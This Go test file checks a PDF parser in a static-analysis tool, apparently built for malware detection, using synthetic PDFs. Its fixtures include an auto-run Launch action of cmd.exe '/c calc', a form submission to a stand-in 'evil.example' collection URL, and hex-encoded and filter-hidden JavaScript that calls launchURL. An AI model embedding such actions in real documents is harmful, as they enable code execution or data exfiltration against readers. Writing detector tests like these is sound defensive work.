package pdf

import (
	"bytes"
	"compress/lzw"
	"context"
	"encoding/ascii85"
	"encoding/hex"
	"fmt"
	"slices"
	"strings"
	"testing"

	"staticbench/internal/derive"
	"staticbench/internal/evidence"
	"staticbench/internal/parsers/internal/parsetest"
	"staticbench/internal/parsers/obj"
)

// objectsPDF is a PDF of the given objects, numbered from 1.
func objectsPDF(objs ...string) []byte {
	var b bytes.Buffer
	b.WriteString("%PDF-1.7\n")
	for i, o := range objs {
		fmt.Fprintf(&b, "%d 0 obj\n%s\nendobj\n", i+1, o)
	}
	fmt.Fprintf(&b, "trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n0\n%%%%EOF\n", len(objs)+1)
	return b.Bytes()
}

func stream(dict string, data []byte) string {
	return fmt.Sprintf("<< %s /Length %d >>\nstream\n%s\nendstream", dict, len(data), data)
}

func mustParse(t *testing.T, name string, data []byte) *obj.File {
	t.Helper()
	f, err := Parse(data)
	if f == nil {
		t.Fatalf("%s: %v", name, err)
	}
	parsetest.Check(t, name, f, data)
	parsetest.Recipes(t, name, f.Parts, func(r string) error { _, err := derive.Parse(r); return err })
	return f
}

func objectRows(t *testing.T, f *obj.File) []obj.Part {
	t.Helper()
	for _, p := range f.Parts {
		if strings.HasPrefix(p.Label, "objects") {
			return p.Children
		}
	}
	t.Fatal("no objects row")
	return nil
}

// TestScripts: a /JS string is a sb.pdf.js value however it is written
// (a literal with escapes and octal codes, hex, UTF-16), located at the
// string; its control characters are kept, and a long one is cut,
// marked and its length kept.
func TestScripts(t *testing.T) {
	long := strings.Repeat("x", 600)
	utf16 := "FEFF" + strings.ToUpper(hex.EncodeToString([]byte("\x00a\x00l\x00e\x00r\x00t")))
	data := objectsPDF(
		`<< /Type /Catalog /OpenAction 2 0 R >>`,
		`<< /S /JavaScript /JS (app.alert\(\'hi\'\);\101\102\n\000end) >>`,
		`<< /S /JavaScript /JS <6170702E6C61756E636855524C2822687474703A2F2F6576696C2229> >>`,
		`<< /S /JavaScript /JS <`+utf16+`> >>`,
		`<< /S /JavaScript /JS (`+long+`) >>`,
	)
	f := mustParse(t, "pdf-js", data)
	got := parsetest.Feature(f, "sb.pdf.js")
	want := []string{"app.alert('hi');AB\n\x00end", `app.launchURL("http://evil")`, "alert", long[:maxText] + obj.Cut}
	if !slices.Equal(got, want) {
		t.Fatalf("sb.pdf.js = %q\nwant %q", got, want)
	}
	sp := parsetest.Spans(f, "sb.pdf.js", want[1])
	if len(sp) != 1 || !bytes.HasPrefix(data[sp[0].Offset:sp[0].End()], []byte("<6170")) || data[sp[0].End()-1] != '>' {
		t.Errorf("the hex script's span is %+v", sp)
	}
	ev, _ := f.Evidence(evidence.BufferID{1})
	for _, e := range ev {
		if e.Value == want[3] && e.Meta["length"] != "600" {
			t.Errorf("the cut script's length is %q", e.Meta["length"])
		}
		if e.Value == want[0] && e.Meta["length"] != "" {
			t.Errorf("a whole script has a length %q", e.Meta["length"])
		}
	}
	if d := objectRows(t, f)[1].Detail; !strings.Contains(d, "open action of obj 1") {
		t.Errorf("the open action's row: %q", d)
	}
}

// TestActions: the file an action names is a feature of its type, the
// /F of a Launch's /Win dictionary and of a form's URL file
// specification included; a file name that is no action's is not.
func TestActions(t *testing.T) {
	data := objectsPDF(
		`<< /Type /Catalog /OpenAction << /S /Launch /Win << /F (cmd.exe) /P (/c calc) >> >> /AA << /O 2 0 R >> >>`,
		`<< /S /SubmitForm /F << /FS /URL /F (http://evil.example/collect) >> >>`,
		`<< /S /GoToR /F (other.pdf) /D [0 /Fit] >>`,
		`<< /S /ImportData /F (data.fdf) >>`,
		`<< /Type /Filespec /F (plain.txt) >>`,
	)
	f := mustParse(t, "pdf-actions", data)
	for path, want := range map[string][]string{
		"sb.pdf.launch.file":       {"cmd.exe"},
		"sb.pdf.launch_parameters": {"/c calc"},
		"sb.pdf.submit_form.url":   {"http://evil.example/collect"},
		"sb.pdf.goto_remote.file":  {"other.pdf"},
		"sb.pdf.import_data.file":  {"data.fdf"},
		"sb.pdf.file_names":        {"cmd.exe", "http://evil.example/collect", "other.pdf", "data.fdf", "plain.txt"},
	} {
		if got := parsetest.Feature(f, path); !slices.Equal(got, want) {
			t.Errorf("%s = %q, want %q", path, got, want)
		}
	}
	if sp := parsetest.Spans(f, "sb.pdf.launch.file", "cmd.exe"); len(sp) != 1 || string(data[sp[0].Offset:sp[0].End()]) != "(cmd.exe)" {
		t.Errorf("launch span %+v", sp)
	}
	if d := objectRows(t, f)[1].Detail; !strings.Contains(d, "additional action /O of obj 1") {
		t.Errorf("the additional action's row: %q", d)
	}
}

// TestIndirectScript: a /JS that names a stream labels the stream's
// object, and the script is read from the stream, through its filters.
func TestIndirectScript(t *testing.T) {
	js := "var s = 'sbgen indirect script'; app.alert(s);"
	var a85 bytes.Buffer
	w := ascii85.NewEncoder(&a85)
	_, _ = w.Write(deflated([]byte(js)))
	_ = w.Close()
	a85.WriteString("~>")
	data := objectsPDF(
		`<< /Type /Catalog /Names << /JavaScript << /Names [(x) 2 0 R] >> >> >>`,
		`<< /S /JavaScript /JS 3 0 R >>`,
		stream("/Filter [/ASCII85Decode /FlateDecode]", a85.Bytes()),
	)
	f := mustParse(t, "pdf-indirect", data)
	rows := objectRows(t, f)
	if d := rows[2].Detail; !strings.Contains(d, "JavaScript of obj 2") {
		t.Errorf("the script's object: %q", d)
	}
	st := rows[2].Children[0]
	if st.Path != "sb.pdf.js" || st.Value != js || !strings.HasSuffix(st.Recipe, "| base85 | zlib_lax") {
		t.Errorf("the script's stream row: %+v", st)
	}
	if sp := parsetest.Spans(f, "sb.pdf.js", js); len(sp) != 1 || sp[0].Range != st.Range {
		t.Errorf("the script is located at %+v", sp)
	}
	b, err := derive.Run(context.Background(), evidence.NewBuffer(evidence.BufferID{1}, data, nil), st.Recipe)
	if err != nil || string(b.Data) != js {
		t.Errorf("%s gives %q: %v", st.Recipe, b.Data, err)
	}
}

// TestFilters: the ASCII85, LZW and RunLength streams, a chain, and a
// PNG predictor under /DecodeParms, each open with their recipe.
func TestFilters(t *testing.T) {
	const text = "sbgen: a stream behind the filters a real PDF writer uses"
	var a85 bytes.Buffer
	w := ascii85.NewEncoder(&a85)
	_, _ = w.Write([]byte(text))
	_ = w.Close()
	var lz bytes.Buffer // Go's encoder grows its codes late: /EarlyChange 0
	lw := lzw.NewWriter(&lz, lzw.MSB, 8)
	_, _ = lw.Write([]byte(text))
	_ = lw.Close()
	rl := append([]byte{byte(len(text) - 1)}, text...)
	rl = append(rl, 0xfd, '!', 0x80) // and "!!!!"
	// Four-byte rows, each filtered with Up: the first holds its bytes,
	// the others the difference from the row before.
	plain := []byte(text[:48])
	var png []byte
	for r := 0; r < len(plain); r += 4 {
		png = append(png, 2)
		for i := r; i < r+4; i++ {
			c := plain[i]
			if r > 0 {
				c -= plain[i-4]
			}
			png = append(png, c)
		}
	}
	data := objectsPDF(
		stream("/Filter /ASCII85Decode", append(a85.Bytes(), "~>"...)),
		stream("/Filter /LZWDecode /DecodeParms << /EarlyChange 0 >>", lz.Bytes()),
		stream("/Filter /LZWDecode", []byte("\x80\x0b\x60\x50\x22\x0c\x0c\x85\x01")),
		stream("/Filter /RL", rl),
		stream("/Filter [/ASCIIHexDecode /FlateDecode] /DecodeParms [null << /Predictor 12 /Columns 4 >>]", []byte(hex.EncodeToString(deflated(png))+">")),
		stream("/Filter /DCTDecode", []byte("not decoded here")),
	)
	f := mustParse(t, "pdf-filters", data)
	parent := evidence.NewBuffer(evidence.BufferID{1}, data, nil)
	for i, c := range []struct{ tail, want string }{
		{"base85", text},
		{"lzw(0)", text},
		{"lzw", "-----A---B"},
		{"runlength", text + "!!!!"},
		{"hex | zlib_lax | predictor(12,columns=4)", string(plain)},
	} {
		st := objectRows(t, f)[i].Children[0]
		if !strings.HasSuffix(st.Recipe, " | "+c.tail) {
			t.Errorf("stream %d: recipe %q, want … | %s", i+1, st.Recipe, c.tail)
			continue
		}
		b, err := derive.Run(context.Background(), parent, st.Recipe)
		if err != nil || string(b.Data) != c.want {
			t.Errorf("stream %d: %s gives %q: %v", i+1, st.Recipe, b.Data, err)
		}
	}
	if st := objectRows(t, f)[5].Children[0]; st.Recipe != "" {
		t.Errorf("a DCT stream has recipe %q", st.Recipe)
	}
}

// TestObjectStreamRows: an object stream behind two filters still gives
// each object it holds a row, and an object in one can be what a
// reference names.
func TestObjectStreamRows(t *testing.T) {
	o1 := "<< /S /URI /URI (http://sbgen.example/objstm-uri) >>"
	o2 := "<< /S /JavaScript /JS (app.alert\\(1\\)) >>"
	hdr := fmt.Sprintf("7 0 8 %d ", len(o1))
	body := hdr + o1 + o2
	enc := hex.EncodeToString(deflated([]byte(body))) + ">"
	data := objectsPDF(
		`<< /Type /Catalog /OpenAction 8 0 R >>`,
		stream(fmt.Sprintf("/Type /ObjStm /N 2 /First %d /Filter [/AHx /Fl]", len(hdr)), []byte(enc)),
	)
	f := mustParse(t, "pdf-objstm", data)
	stm := objectRows(t, f)[1]
	if len(stm.Children) != 3 {
		t.Fatalf("object stream rows: %+v", stm.Children)
	}
	r7, r8 := stm.Children[1], stm.Children[2]
	if r7.Label != "obj 7 0" || !strings.Contains(r7.Detail, "inside ObjStm 2") || !strings.Contains(r7.Detail, "/URI") {
		t.Errorf("obj 7: %+v", r7)
	}
	if r8.Label != "obj 8 0" || !strings.Contains(r8.Detail, "open action of obj 1") {
		t.Errorf("obj 8: %+v", r8)
	}
	parent := evidence.NewBuffer(evidence.BufferID{1}, data, nil)
	for _, c := range []struct {
		row  obj.Part
		want string
	}{{r7, o1}, {r8, o2}} {
		b, err := derive.Run(context.Background(), parent, c.row.Recipe)
		if err != nil || string(b.Data) != c.want {
			t.Errorf("%s: %s gives %q: %v", c.row.Label, c.row.Recipe, b.Data, err)
		}
	}
	if got := parsetest.Feature(f, "sb.pdf.js"); !slices.Equal(got, []string{"app.alert(1)"}) {
		t.Errorf("sb.pdf.js = %q", got)
	}
	if sp := parsetest.Spans(f, "sb.pdf.uris", "http://sbgen.example/objstm-uri"); len(sp) != 1 || sp[0].Range != stm.Children[0].Range {
		t.Errorf("the URI in the object stream is located at %+v", sp)
	}
}

// TestReferenceRevision: with no cross-reference table to say which of
// two objects numbered alike a reference names, it is the one of the
// reference's own revision, else the latest before it (real files: an
// exploit PDF with a decoy joined after it, whose obj 21 is a CMap).
func TestReferenceRevision(t *testing.T) {
	first := objectsPDF(`<< /Type /Catalog /OpenAction 2 0 R >>`, `<< /S /JavaScript /JS 3 0 R >>`, stream("", []byte("app.alert('first')")))
	second := objectsPDF(`<< /Type /Catalog >>`, `<< /Type /Pages >>`, stream("", []byte("/CIDInit /ProcSet findresource begin")))
	update := "4 0 obj\n<< /S /JavaScript /JS 3 0 R >>\nendobj\ntrailer\n<< /Root 1 0 R >>\n%%EOF\n"
	data := slices.Concat(first, second, []byte(update))
	f := mustParse(t, "pdf-revisions", data)
	if got := parsetest.Feature(f, "sb.pdf.js"); !slices.Equal(got, []string{"app.alert('first')", "/CIDInit /ProcSet findresource begin"}) {
		t.Errorf("sb.pdf.js = %q", got)
	}
	rows := objectRows(t, f)
	if len(rows) != 7 {
		t.Fatalf("%d objects", len(rows))
	}
	if d := rows[2].Detail; !strings.Contains(d, "JavaScript of obj 2") || strings.Contains(d, "obj 4") {
		t.Errorf("the first obj 3: %q", d)
	}
	if d := rows[5].Detail; !strings.Contains(d, "JavaScript of obj 4") || strings.Contains(d, "obj 2") {
		t.Errorf("the second obj 3, which the update's obj 4 names: %q", d)
	}
}
